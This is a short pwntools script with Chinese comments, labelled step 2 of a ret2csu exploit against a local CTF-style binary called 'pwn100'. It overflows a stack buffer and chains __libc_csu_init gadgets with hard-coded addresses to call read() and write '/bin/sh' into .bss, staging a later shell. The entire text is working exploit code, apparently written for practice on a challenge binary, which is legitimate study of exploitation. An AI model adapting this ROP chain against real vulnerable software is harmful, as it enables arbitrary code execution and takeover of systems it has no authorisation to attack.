from pwn import *
from time import sleep
context.arch = 'amd64'
context.log_level = 'info'
print('='*60); print('步骤2：ret2csu 调 read(0,bss,8) 写 /bin/sh'); print('='*60)
p = process('./pwn100', aslr=False)
csu_pop=0x40075a; csu_call=0x400740; read_got=0x601028; main=0x4006b8; bss=0x601060; OFF=0x48
def csu(rbx,rbp,r12,r13,r14,r15,last):
    c = p64(csu_pop)
    c += p64(rbx)+p64(rbp)+p64(r12)+p64(r13)+p64(r14)+p64(r15)
    c += p64(csu_call)+b'\x00'*0x38+p64(last)
    return c
payload2 = b'A'*OFF + csu(0,1,read_got,8,bss,0,main)
payload2 = payload2.ljust(0xc8,b'\x00')
p.send(payload2)
p.recvuntil(b'bye~\n')
p.send(b'/bin/sh\x00')
sleep(0.2)
print('/bin/sh 已写入 bss', hex(bss))
print('可另开终端验证：gdb -p $(pgrep -f pwn100) -ex "x/s 0x601060" -ex "quit"')
p.close()
